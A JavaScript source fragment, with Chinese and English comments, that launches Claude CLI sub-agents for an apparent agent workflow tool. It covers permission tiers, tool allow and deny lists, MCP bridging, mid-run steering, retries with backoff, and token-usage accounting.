  const roleGuard = clampAgentRoleToParent(role, tier0, permModeOverride === 'plan' ? 'plan' : (permModeOverride || config.permissionMode || 'default'));
  const tier = roleGuard.toolTier;
  if (roleGuard.clamped) { try { logEvent({ kind: 'agent_role_clamped', engine: 'claude', roleId: role && role.id || '', source: role && role.source || '', clamped: roleGuard.clamped }); } catch { /* 遥测不阻断 */ } }
  const roleMode = roleGuard.permissionMode;
  // 线程 / 工作流下发的只做计划档压过角色自带的档(与 OpenAI 路径 08 runSubAgentCoreBody 同一条优先级)。
  const requestedMode = permModeOverride === 'plan' ? 'plan' : (roleMode || permModeOverride || config.permissionMode || 'default');
  const grant = claudeSubagentPermission(requestedMode, tier, role && role.claudeTools);
  const second = await claudeFolderRules(SecondFolderHooks.forClaude(parentSession, config), subagentId, cmdLineBudgetFor(fakeClaude ? process.execPath : claude));   // the second folder of the thread (03ab) belongs to its helpers as well
  const effMode = grant.mode;

  // Keep the print-mode process input channel open. Claude's documented stream-json input accepts additional
  // user envelopes while a turn is running, which lets the workflow orchestrator steer a long Claude node
  // directly instead of storing a note that only downstream nodes could see after it was already too late.
  const args = ['-p', '--input-format', 'stream-json', '--output-format', 'stream-json', '--verbose'];
  const pm = claudePermissionMode(effMode); if (pm) args.push('--permission-mode', pm);
  if (subModel && subModel !== 'inherit') args.push('--model', subModel);
  const effort = EffortLevels.settle(EffortLevels.match(EffortLevels.CLI, subModel), config.claudeThinkingEffort);
  if (effort) args.push('--effort', effort);
  if (grant.tools.length) args.push('--allowed-tools', grant.tools.join(','));
  // read / edit 节点与按档收紧的节点不挂桥接面(下面 mcpConfigPath 的安全裁定),而 CLI 照样从用户级配置加载 ACC、照样认用户自己的放行规则:明着拒。
  await DesktopHandsHooks.ready?.(config);
  // Asked once, for the arguments and for what it is told later (05a), or the two say different things about the desktop tools.
  const off = claudeSwitchedOffTools(config, sessionDesktopToolsOf(parentSession), { component: tier === 'exec' && !grant.capped, servers: [role?.mcpServers?.length ? role.mcpServers : null, parentSession?.mcpServers] });
  const liveRights = claudeHelperRights({ config, parentSession, role, tier, roleMode, given: permModeOverride || config.permissionMode || 'default', second, off });
  const denied = [...new Set([...grant.deny, ...off, ...second.line])];
  if (denied.length) args.push('--disallowed-tools', denied.join(',')); // 节点档位硬上限,下面的命令行阶梯永不丢它
  // 内置角色的 100/150 是旧的工具检查点，不能偷偷变成 CLI 的强制停机回合数。
  const turnBudget = claudeSubAgentTurnBudget(maxIters, role);
  if (turnBudget > 0) args.push('--max-turns', String(Math.round(turnBudget)));
  // DAG subagents do not inherit the main turn's append prompt, so give them the same final language rule.
  // 2026-10:角色提示词(role.prompt)也走这里 —— 修前 Claude 节点只带语言政策,Reviewer 不改文件、Verifier 不改产品代码、
  // Critic 默认怀疑这些靠提示词立的规矩在 Claude 引擎下全丢(OpenAI 路径 runSubAgentCoreBody 一直把它放进系统提示)。
  // 下面的命令行阶梯若丢掉 --append-system-prompt,角色提示改放进首条用户消息(stdin,不受命令行长度限制),不会丢。
  const roleBrief = role && role.prompt ? `角色：${role.label || role.id}\n${role.prompt}` : '';
  let roleBriefInTask = false;
  args.push('--append-system-prompt', appendResponseLanguagePolicy(roleBrief ? roleBrief + '\n\n' : '', config, 0, task));
  if (cwd) args.push('--add-dir', cwd);
  args.push(...second.args, ...addDirArgs(second.dirs, cmdLineBudgetFor(fakeClaude ? process.execPath : claude)));
  // 第28波(§28a):Claude 引擎【不适用】服务端子代理压缩(maybeCompactSubHistory)—— claude CLI 自管上下文窗口与压缩,
  // 服务端一次性 spawn 后只累积 assistantText/resultText 求聚合结果,不持有可压缩的 history 数组。与上文桥接分级不对称同源
  // (两引擎有意不对称)。故此函数【不】引入 subHistory/maybeCompactSubHistory —— 有意为之,非遗漏(e2e 源锁断言之)。
  // Bridged (external/desktop MCP) servers attach ONLY at 'exec' tier on the Claude path — 有意与 OpenAI 路径
  // 的分级开放**不对称**(第22波安全裁定): CLI 的 --allowed-tools 在 bypass 许可模式下不是硬限制(bypass 跳过一切
  // 许可),挂上 mcp-config 即意味着子进程可调用该服务器的任意工具(含桌面全控),无法像 runSubAgentCore 那样按
  // bridgedToolTier 逐工具硬过滤。在 CLI 提供逐工具硬白名单语义前,read/edit 维持不挂桥接面。An explicit
  // role.mcpServers narrows an exec-tier node to just those servers; empty/absent means everything the
  // workbench has configured (generateAgentNodeMcpConfig mirrors generateSessionMcpConfig, keyed by subagentId).
  const roleMcpServers = (role && role.mcpServers) || [];
  const mcpConfigPath = (tier === 'exec' && !grant.capped)
    ? await generateAgentNodeMcpConfig(subagentId, config.mcpCommandMode, roleMcpServers, parentSession?.mcpServers) : '';
  if (mcpConfigPath) args.push('--mcp-config', mcpConfigPath);

  // cmd8191 防线(子代理): 子代理 args 小(无技能索引),但自定义 role.claudeTools/超长路径仍可能顶爆 cmd 上限。
  // 降级阶梯: ① 先把角色提示挪进首条用户消息,仍超再丢整条 --append-system-prompt(语言政策) ② 非 plan 模式丢 --allowed-tools
  // (bypass/auto 下它不是硬安全边界——bypass 跳过一切许可,见上方分级注释;plan 模式与按档收紧的 dontAsk 下它就是授权,不丢)
  // ③ 仍超 → 明确报错(分类器把「命令行太长。」列为 definitive,不会无谓重试 3 次)。
  {
    const guardCmd = fakeClaude ? process.execPath : claude;
    const guardBudget = cmdLineBudgetFor(guardCmd);
    if (guardBudget > 0 && spawnCmdLineLength(guardCmd, args) > guardBudget) {
      const pi = args.indexOf('--append-system-prompt');
      // ①a 先只把角色提示挪进首条用户消息(角色提示可长达 8000 字,是最常见的超预算原因),语言 / 工程政策留在 argv;
      // ①b 仍超才整条丢掉(修前一步就整条丢,语言政策跟着没了)。
      if (pi >= 0 && roleBrief) { args[pi + 1] = appendResponseLanguagePolicy('', config, 0, task); roleBriefInTask = true; }
      if (pi >= 0 && spawnCmdLineLength(guardCmd, args) > guardBudget) args.splice(pi, 2);
      if (spawnCmdLineLength(guardCmd, args) > guardBudget && effMode !== 'plan' && !grant.capped) {
        const ti = args.indexOf('--allowed-tools');
        if (ti >= 0) args.splice(ti, 2);
      }
      if (spawnCmdLineLength(guardCmd, args) > guardBudget) {
        return { ok: false, error: `Claude CLI 命令行超预算(${guardBudget} 字符):角色工具清单/路径过长,请精简该角色的 claudeTools 或缩短工作目录路径`, iters: 0, toolCalls: 0 };
      }
    }
  }

  let spawn;
  try { spawn = fakeClaude ? { command: process.execPath, args: [fakeClaude, ...args], opts: {} } : batchSafeSpawn(claude, args, { cwd }); }
  catch (error) { return { ok: false, error: error.message, iters: 0, toolCalls: 0 }; }   // a program of the work folder would be started instead (01d)
  const env = effectiveAnthropicEnv(config);
  for (const key of ['WCW_SESSION_ID', 'WCW_PORT', 'WCW_HOST', 'WCW_TOKEN']) delete env[key];
  for (const key of ['RUYI_INTERNAL_MCP_CAP', 'RUYI_INTERNAL_MCP_PORT']) delete env[key];
  if (fakeClaude) env.WCW_FAKE_INTERACTIVE = '1';

  onEvent({ type: 'subagent', id: subagentId, state: 'start', task: String(displayTask != null ? displayTask : task || ''), toolTier: tier, agentKey, dependsOn: dependsOn || [], roleId: role && role.id || '', roleLabel: role && role.label || '', model: subModel || 'inherit', permissionMode: roleGuard.permissionMode || 'inherit', ...(roleGuard.clamped ? { roleClamped: roleGuard.clamped } : {}), mcpServers: roleMcpServers, engine: 'claude' });

  const workingDir = cwd || process.cwd();
  // Only an actual dontAsk ceiling with the read deny-list is a shared
  // admission. An advertised read tier alone (auto, bypass, plan) isn't proof.
  const readOnly = tier === 'read' && grant.capped && grant.mode === 'dontAsk' && !mcpConfigPath &&
    grant.tools.length > 0 && grant.tools.every(t => CLAUDE_SUBAGENT_TIER_TOOLS.read.includes(t)) &&
    CLAUDE_SUBAGENT_TIER_DENY.read.every(t => grant.deny.includes(t));
  // Claude CLI 节点的空闲上限跟用户设置走(turnIdleTimeoutMs,出厂 10 分钟,可调到 60 分钟)。修前这里还封了一道 10 分钟的顶
  // (Math.min(…, 600000)),于是把「一个回合多久没动静算卡住」调大对 Claude 节点完全无效。env 缝 WCW_TURN_IDLE_MS 与 05 的主回合同名同义。
  const idleLimitMs = Math.max(1000, Number(process.env.WCW_TURN_IDLE_MS) || Number(config.turnIdleTimeoutMs) || 600000);

  // v1.4.5: transient-error resilience parity with runSubAgentCore (OpenAI path) + streamWithFailover
  // (parent turn). The CLI is retried inline a bounded number of times when a failure is classified
  // transient by classifyClaudeSubagentFailure AND made no progress (防重放). One shared abort handler
  // kills whichever child is current; the watchdog is per-attempt.
  let killed = false;
  let currentChild = null, letGo = null;   // letGo: of one that asks Ruyi about its changes: its input stays open until it is gone (05a)
  const onAbort = () => { killed = true; if (currentChild) { if (!letGo?.()) try { currentChild.stdin.end(); } catch { /* ignore */ } killChildTree(currentChild.pid); } };

  // 45c:over_window 重试时的可变任务(缩载);初值 = 原任务。
  let taskForAttempt = task, overWindowShrunk = false;
  let unread = [];   // what was said to the last program and has not certainly reached its model: the next one is told (05a)
  const theirNotes = await secondNotesFor(parentSession, config, workingDir, true);   // of the second folder; Claude Code does not read them itself
  if (ctrl && ctrl.signal) { if (ctrl.signal.aborted) killed = true; else ctrl.signal.addEventListener('abort', onAbort, { once: true }); }
  // One CLI spawn attempt -> collected exit/output state. Does NOT decide retry; the loop below does.
  const runOnce = async () => {
    if (typeof PrivacyGateway !== 'undefined') PrivacyGateway.assertSupported(await readConfig(), 'cli');
    const shared = readOnly && await fsp.stat(workingDir).then(s => s.isDirectory(), () => false);
    const raw = mcpConfigPath && JSON.parse(await fsp.readFile(mcpConfigPath, 'utf8'));
    const leave = await enterCliAttempt?.(shared ? 'read' : 'write', raw?.mcpServers);
    let closed;
    try {
      ctrl?.signal?.throwIfAborted();
      if (!shared) await fsp.mkdir(workingDir, { recursive: true }).catch(() => {});
      // Mint the per-attempt credentials only after directory admission.
      let internalMcpGrant = null;
      if (mcpConfigPath) {
        const own = raw.mcpServers?.[RUYI_MCP_SERVER_ID];
        if (own) {
          internalMcpGrant = InternalMcpHooks.createNode({ config, context: cliNodeContext });
          own.env = InternalMcpHooks.launchEnv(internalMcpGrant);
          await atomicWriteJson(mcpConfigPath, raw);
        }
      }
      const memory = stepMemory ? await ThreadMemoryHooks.forHelper({ parentSession, config, cliType: 'claude', signal: ctrl?.signal, ...stepMemory }) : null; await memory?.refresh();   // 13k2: as it is after all the waiting, also that for the search
      if (internalMcpGrant) internalMcpGrant.memoryRead = memory?.read;
      // Recheck after a potentially long resource wait, adjacent to spawn.
      ctrl?.signal?.throwIfAborted();
      if (typeof PrivacyGateway !== 'undefined') PrivacyGateway.assertCliAllowed();
      return await new Promise(resolve => {
    const child = cp.spawn(spawn.command, spawn.args, { cwd: workingDir, env, windowsHide: true, stdio: ['pipe', 'pipe', 'pipe'], ...launchOptions(spawn, env) });
    closed = new Promise(done => child.once('close', done));
    currentChild = child;
    if (internalMcpGrant) {
      try { InternalMcpHooks.bindNode(internalMcpGrant, child); }
      catch (error) { try { child.stdin.end(); } catch {} killChildTree(child.pid); throw error; }
    }
    let lastEventAt = Date.now();
    // Idle watchdog - a wedged CLI must not hang the whole DAG run forever (per-attempt).
    const watchdog = setInterval(() => { if (!killed && AwakeTime.since(lastEventAt) > idleLimitMs) onAbort(); }, 5000);
    child.stdin.on('error', () => {}); // ignore EPIPE if the child exits first
    let stdinClosed = false, begun = false; const words = claudePutIn(unread);   // 05a
    const gone = () => letGo !== leaveIt || killed, leaveIt = letGo = () => { if (!rights.guarded()) return false; rights.dispose(); return true; };
    const rights = followClaudeRights(CLAUDE_RIGHTS_HOST, { ...liveRights, write: message => { if (stdinClosed || begun && rights.guarded() && gone()) return false; try { child.stdin.write(JSON.stringify(message) + '\n', 'utf8'); return true; } catch { return false; } },
      onCheck: claudeCheckSaid(parentSession?.id, onEvent, liveRights.bare, { subagentId }), silence: idleLimitMs, more: () => drainSteers() > 0 || saying !== null, onStuck: done => { if (done) killChildTree(child.pid); else onAbort(); },
      onMissed: () => onEvent({ type: 'cli_rights', agentCliType: 'claude', agentCliLabel: AGENT_CLI_TYPES.claude.label, state: 'kept', subagentId }) });
    let saying = null, ending = false;
    const closeStdin = () => {
      ending = true; if (!stdinClosed && !saying) rights.end(() => { if (rights.guarded() && gone()) return; stdinClosed = true; try { child.stdin.end(); } catch { /* already closed */ } });
    };
    // What the thread was given or lost meanwhile goes along with the words (13k2). That has to be looked up first; until then nothing else goes and its input stays open.
    const say = news => {
      let delivered = 0;
      for (const word of words.waiting()) {   // also what the program before this one was given and has not read
        if (stdinClosed || killed || settled) return delivered;
        try { if (typeof PrivacyGateway !== 'undefined') PrivacyGateway.assertCliAllowed(); } catch { return delivered; }
        const { message } = word.envelope, envelope = news ? { ...word.envelope, message: { ...message, content: [...message.content, { type: 'text', text: news.text }] } } : word.envelope;
        try {
          child.stdin.write(JSON.stringify(envelope) + '\n', 'utf8');
          news?.told(); news = null;
          words.written(word.envelope); rights.tookMessage(); delivered += 1;
          lastEventAt = Date.now();
          if (!word.shown) onEvent({ type: 'subagent_steered', subagentId, text: word.text });
          word.shown = true;
        } catch { /* the process may have completed between the queue drain and write */ }
      }
      return delivered;
    };
    const drainSteers = () => {
      if (stdinClosed || killed || !begun || typeof getSteer !== 'function') return 0;
      let steers = [];
      try { steers = getSteer() || []; } catch { steers = []; }
      steers.forEach((raw, i) => { const text = String(raw || '').trim(); if (text) words.put({ text, own: i >= steers.kept, envelope: buildUserEnvelope('[编排者插话] ' + text + (steerReminder || '')) }, true); });   // own: a word of Ruyi (09 nodeSteerDesk)
      const waiting = words.waiting().length;
      if (!waiting || saying) return 0;
      if (!memory) return say(null);
      saying = memory.news().catch(() => null).then(news => { saying = null; say(news); if (ending) closeStdin(); });
      return waiting;
    };
    const first = () => { begun = true; memory?.changed(); try { child.stdin.write(JSON.stringify(buildUserEnvelope((theirNotes ? theirNotes + '\n\n' : '') + (roleBriefInTask ? roleBrief + '\n\n' : '') + (memory ? memory.into(String(taskForAttempt || '')) : String(taskForAttempt || '')))) + '\n', 'utf8'); memory?.handed(); } catch { /* ignore */ } };
    if (!rights.guarded()) first(); else void rights.ready().then(() => memory?.refresh()).then(() => {   // no work before it is sure that it asks; that can last some seconds
      if (stdinClosed || gone()) return;
      try { if (typeof PrivacyGateway !== 'undefined') PrivacyGateway.assertCliAllowed(); } catch { return onAbort(); }
      first();
    }, onAbort);
    // Polling is intentionally local to this child attempt. It supports both a user steering a live node and
    // the scheduler's automatic wrap-up instruction; queued messages are consumed in order and acknowledged
    // through the same subagent_steered event as Provider nodes.
    const steerTimer = setInterval(drainSteers, 250);
    if (steerTimer && steerTimer.unref) steerTimer.unref();
    let stderrText = '';
    child.stderr.on('data', chunk => { stderrText += decodeClaudeCliText(chunk); lastEventAt = Date.now(); });

    let assistantText = '';
    let progressChars = 0; // v1.4.6 (C): high-water mark of chars already reported via subagent_progress (resets per attempt)
    let toolCallCount = 0;
    let resultOk = true, resultText = '', gotResult = false, sayingFrom = 0;   // sayingFrom: where the text after the last answer begins
    const saidSince = () => (rights.guarded() ? assistantText.slice(sayingFrom).trim() : '');   // one that asks Ruyi may answer more than once
    // v1.4-OSS 用量看板(补): per-attempt token accounting. The result frame's usage is the turn's CUMULATIVE
    // total — preferred when a field is populated. Absent it (an attempt that died before the result frame),
    // fall back to this attempt's msg_usage. The real CLI splits one multi-content-block assistant message into
    // several msg_usage events REPEATING the same usage, so summing虚计 2-3x; we take Math.max instead (帧内
    // 重复被 max 天然去重). Across API calls this max is a deliberate CONSERVATIVE lower bound (取最大一次调用) —
    // mirrors the main turn's maxCtxInput semantics.
    let resultUsage = null;
    const toolInputs = new Map(); // tool_use id → 调用,等结果到了交给 HyperLink 记账(见下)
    let msgBillInMax = 0, msgBillOutMax = 0;
    // No --include-partial-messages here (a DAG node's aggregated result is all runAgentWorkflow consumes),
    // so parseClaudeEvent only ever emits whole (non-partial) text - no delta/whole dedup needed.
    const consumeLine = line => {
      if (!line.trim()) return;
      lastEventAt = Date.now();
      const evt = safeJsonParse(line);
      words.hear(evt); if (!evt || rights.hear(evt)) return;
      for (const ev of parseClaudeEvent(evt)) {
        if (ev.kind === 'text') {
          assistantText += ev.text;
          // v1.4.6 (C): emit a progress milestone each time streamed text crosses another
          // CLAUDE_PROGRESS_CHAR_STEP boundary so a long, tool-less generation shows live activity.
          if (assistantText.length - progressChars >= CLAUDE_PROGRESS_CHAR_STEP) {
            progressChars = assistantText.length;
            onEvent({ type: 'subagent_progress', subagentId, chars: assistantText.length, note: `生成中 · ${assistantText.length} 字`, noteCode: 'generating' });   // 第三波 M4:note 是写日志的中文,noteCode 让前端按界面语言出字
          }
        }
        else if (ev.kind === 'tool_use') { toolCallCount += 1; toolInputs.set(ev.id, { ...ev, over: parentSession && cliWorksInSecond(parentSession, config, ev, subagentId + '/' + (evt.parent_tool_use_id || '')) }); onEvent({ type: 'tool_use', id: ev.id, name: ev.name, input: ev.input, subagentId }); }
        else if (ev.kind === 'tool_result') {
          onEvent({ type: 'tool_result', id: ev.id, content: ev.content, isError: ev.isError, subagentId });
          // 助手的 CLI 自己接着组件的 MCP:它提交的作业只有这里听得到(与 05 主回合同一句),记在主会话的文件夹名下。
          const call = toolInputs.get(ev.id);
          toolInputs.delete(ev.id); call?.over?.(ev);
          if (call && !ev.isError && parentSession) RuyiHyperLink.overheard([call.name], call.input, ev.content, { session: parentSession, config, workingDir: parentSession.cwd });
        }
        else if (ev.kind === 'result') {
          if (rights.guarded()) resultText = ev.result || saidSince() || (resultOk ? resultText : ''); else if (ev.result) resultText = ev.result;
          resultOk = ev.ok !== false;
          gotResult = true; sayingFrom = assistantText.length;
          if (ev.usage && typeof ev.usage === 'object') resultUsage = ev.usage;
          // Drain a steer that raced the result frame before signalling EOF. Any already-written envelope
          // remains ahead of EOF and Claude processes it as the final turn; with no steer this closes normally.
          drainSteers();
          closeStdin();
        }
        else if (ev.kind === 'msg_usage' && ev.usage && typeof ev.usage === 'object') { msgBillInMax = Math.max(msgBillInMax, Number(ev.usage.input_tokens) || 0); const mo = Number(ev.usage.output_tokens) || 0; msgBillOutMax = Math.max(msgBillOutMax, mo > 0 ? mo : 0); }
      }
    };
    // 117q-B1(30 号文 §4.1):与 05-claude-engine.js 逐字节相同的旧缺陷——走 createNdjsonLineFeeder 而非逐块
    // toString,chunk 边界不保证落在字符边界上,被切开的 CJK 字节不能各自独立解码。
    const stdoutFeeder = createNdjsonLineFeeder(consumeLine);
    child.stdout.on('data', chunk => { stdoutFeeder.push(chunk); });
    let settled = false;
    const finish = exitCode => { if (settled) return; settled = true; rights.dispose(); clearInterval(watchdog); clearInterval(steerTimer); closeStdin(); stdoutFeeder.flush(); currentChild = null;
      unread = words.left(exitCode === 0 && !killed && !rights.cut()).filter(word => !word.own);
      if (gotResult && saidSince()) resultText = [resultText, saidSince()].filter(Boolean).join('\n\n');   // it went while it was still saying something
      resolve({ exitCode, stderrText, assistantText, toolCallCount, resultOk, resultText, gotResult, resultUsage, msgBillInMax, msgBillOutMax }); };
    child.on('error', () => finish(-1));
    child.on('close', code => finish(rights.cut() && !killed ? 0 : code == null ? -1 : code));
      });
    } finally {
      // A child error or failed relay binding can precede process teardown.
      // Keep the directory protected until the pipes and process have closed.
      if (closed) await closed;
      leave?.();
    }
  };
  const MAX_ATTEMPTS = 3;
  let lastFinalText = '', lastErr = '', lastToolCalls = 0;
  // v1.4-OSS 用量看板(补): accumulate tokens across ALL attempts (a failed attempt still burned real tokens).
  // Written ONCE at every exit path via the finally below. Accounting is fully defensive — it can never change
  // the sub-agent's return value or throw (appendUsageLedger is itself fire-and-forget and skips zero-token rows).
  // ledgerEstimated flips true whenever an attempt fell back to the msg_usage max (保守下限, not the exact
  // cumulative result usage) so the row is honestly badged 估算.
  // P2-18(30号文§3 总表): ledgerCachedIn —— 同一批次三处「Claude 引擎从不写 cachedInTok」缺口之一,累加口径
  // 与 05-claude-engine.js 的主回合读法对齐(cache_read_input_tokens + cache_creation_input_tokens);只在
  // 「信任 result 帧」分支累加(与 ledgerIn/ledgerOut 同一 FIELD-LEVEL source select,msg_usage 兜底帧没有
  // cache 字段)。
  // hunt2-engines#2:ledgerIn 记账本口径(输入 + 缓存读 + 缓存创建,与 05 主回合 turnUsageRows 同一归一)。
  let ledgerIn = 0, ledgerOut = 0, ledgerCachedIn = 0, ledgerEstimated = false;
  try {
    // 架构还债批 2·A:重试骨架走 04h 的 withTransientRetry(与 08 的 OpenAI 子回合同一份)。本处口径原样:总共至多
    // MAX_ATTEMPTS 次(= MAX_ATTEMPTS-1 次重试);每次尝试前查 killed;失败先记账与 last*,再由 classifyClaudeSubagentFailure
    // 裁决;重试前发 retry 事件,再睡 min(2000, 300·attempt)(可被中止截断)。attempt = 本次之前已用掉的重试数 + 1。
    let okText = null, okToolCalls = 0, retryReason = '';
    await withTransientRetry({
      maxRetries: MAX_ATTEMPTS - 1,
      isAborted: () => killed,
      signal: ctrl && ctrl.signal,
      // Bounded backoff an abort can cut short (the same abortableDelay as runSubAgentCore's transient-retry sleep).
      backoffMs: attempt => Math.min(2000, 300 * attempt),
      attempt: async () => {
        const res = await runOnce();
        try {
          // FIELD-LEVEL source select (保守语义): trust the result frame's usage only when a field is actually
          // populated (>0). A result frame carrying an empty usage:{} must NOT record a bogus 0 — fall back to
          // this attempt's msg_usage max (帧内已去重) and flag the row estimated. Zero on both sides = nothing
          // billable this attempt.
          const ru = res.resultUsage;
          const ruIn = ru ? (Number(ru.input_tokens) || 0) : 0, ruOut = ru ? (Number(ru.output_tokens) || 0) : 0;
          const ruCachedIn = ru ? (Number(ru.cache_read_input_tokens) || 0) + (Number(ru.cache_creation_input_tokens) || 0) : 0;
          if (ruIn > 0 || ruOut > 0) { ledgerIn += ruIn + ruCachedIn; ledgerOut += ruOut; ledgerCachedIn += ruCachedIn; }
          else if ((Number(res.msgBillInMax) || 0) > 0 || (Number(res.msgBillOutMax) || 0) > 0) {
            ledgerIn += Number(res.msgBillInMax) || 0; ledgerOut += Number(res.msgBillOutMax) || 0; ledgerEstimated = true;
          }
        } catch { /* never let accounting break the attempt */ }
        return res;
      },
      classify: (res, { retries }) => {
        const attempt = retries + 1;
        const finalText = (res.resultText || res.assistantText).trim();
        const ok = !killed && res.exitCode === 0 && res.resultOk && !!finalText;
        if (ok) { okText = finalText; okToolCalls = res.toolCallCount; return 'done'; }
        lastFinalText = finalText; lastToolCalls = res.toolCallCount;
        lastErr = killed ? '节点已中止或空闲超时' : (String(res.stderrText || '').trim().slice(0, 2000) || finalText || `claude 退出码 ${res.exitCode}`);
        const cls = classifyClaudeSubagentFailure({ killed, exitCode: res.exitCode, stderrText: res.stderrText, assistantText: res.assistantText, toolCallCount: res.toolCallCount, gotResult: res.gotResult, resultOk: res.resultOk, resultText: res.resultText });
        if (killed || !cls.retry || attempt >= MAX_ATTEMPTS) return 'stop';
        // 45c:over_window → 缩载后新鲜重试(一次性 spawn 无 resume,超窗 = 任务载荷本身过大;cap 60K 字符)。
        // 45f P3-7:任务本就不超 60K 时缩无可缩(超窗根因是系统提示/schema),重试必败 —— 不再白烧一次 spawn。
        if (cls.reason === 'over_window') {
          const raw = String(task || '');
          if (overWindowShrunk || raw.length <= 60000) return 'stop';
          overWindowShrunk = true;
          taskForAttempt = raw.slice(0, 60000) + `\n\n…(原任务 ${raw.length} 字符,上次因上下文超限失败已截断;请聚焦完成可达部分)`;
        }
        retryReason = cls.reason;
        return 'retry';
      },
      onRetry: (res, attempt) => {
        onEvent({ type: 'subagent', id: subagentId, state: 'retry', attempt: attempt + 1, maxAttempts: MAX_ATTEMPTS, reason: retryReason, error: String(res.stderrText || '').trim().slice(0, 500) || `claude 退出码 ${res.exitCode}` });
      },
    });
    if (okText !== null) {
      onEvent({ type: 'subagent', id: subagentId, state: 'end', ok: true, resultChars: okText.length, ...helperSays(okText), task: String(displayTask != null ? displayTask : task || ''), tookMs: Date.now() - started, agentKey, dependsOn: dependsOn || [], roleId: role && role.id || '', roleLabel: role && role.label || '', model: subModel || 'inherit', engine: 'claude' });
      return { ok: true, result: okText, iters: 1, toolCalls: okToolCalls };
    }
    if (!killed && lastFinalText.trim().length >= 80 && lastToolCalls > 0) {
      onEvent({ type: 'subagent', id: subagentId, state: 'end', ok: true, degraded: true, resultChars: lastFinalText.length, ...helperSays(lastFinalText), task: String(displayTask != null ? displayTask : task || ''), tookMs: Date.now() - started, agentKey, dependsOn: dependsOn || [], roleId: role && role.id || '', roleLabel: role && role.label || '', model: subModel || 'inherit', engine: 'claude' });
      return { ok: true, degraded: true, warning: lastErr || 'Claude CLI exited after producing usable output', result: lastFinalText, iters: 1, toolCalls: lastToolCalls };
    }
    onEvent({ type: 'subagent', id: subagentId, state: 'end', ok: false, resultChars: lastFinalText.length, ...helperSays(lastErr || lastFinalText), task: String(displayTask != null ? displayTask : task || ''), tookMs: Date.now() - started, agentKey, dependsOn: dependsOn || [], roleId: role && role.id || '', roleLabel: role && role.label || '', model: subModel || 'inherit', engine: 'claude' });
    return { ok: false, error: lastErr || '子代理未产出结论', result: lastFinalText, iters: 1, toolCalls: lastToolCalls };
  } finally {
    ctrl?.signal?.removeEventListener?.('abort', onAbort);
    for (const { text, state } of unread) onEvent({ type: 'subagent_steer_unread', subagentId, text, maybe: state === 'maybe' });   // nobody is started again
    // v1.4-OSS 用量看板(补): ONE ledger row for the whole node (accumulated across attempts).
    // No parentSession → nothing to anchor a row to; skip. Zero-token rows are
    // dropped inside appendUsageLedger, so the 'CLI 未找到' early-return above (never reaches here anyway) needs
    // no special case, and a purely-aborted node with no usage records nothing.
    try {
      if (parentSession) {
        appendUsageLedger({
          sessionId: parentSession.id, engine: 'claude', provider: claudeLedgerSource(config),
          // A workflow node can pass model:'inherit' straight through (subModel === 'inherit'); the model that
          // actually ran is then config.model — record that, never the literal 'inherit'.
          model: (subModel && subModel !== 'inherit') ? subModel : (config.model || ''), inTok: ledgerIn, outTok: ledgerOut,
          cachedInTok: ledgerCachedIn, estimated: ledgerEstimated, turnSeq: parentSession.turnSeq,
          kind: 'subagent', agentKey, subagentId,
        });
        // 29c: 用量随事件上抛 —— DAG 节点的 nodeEvent 借此把 token 累进 run.usageTotals(前端画布迷你条
        // 与运行卡 chip 早已防御性读这些字段,"后端并行落地中"说的就是这里)。与 ledger 同源同值。
        onEvent({ type: 'subagent_usage', id: subagentId, agentKey, inTok: ledgerIn, outTok: ledgerOut, estimated: ledgerEstimated });
      }
    } catch { /* accounting must never break the sub-agent */ }
  }
}
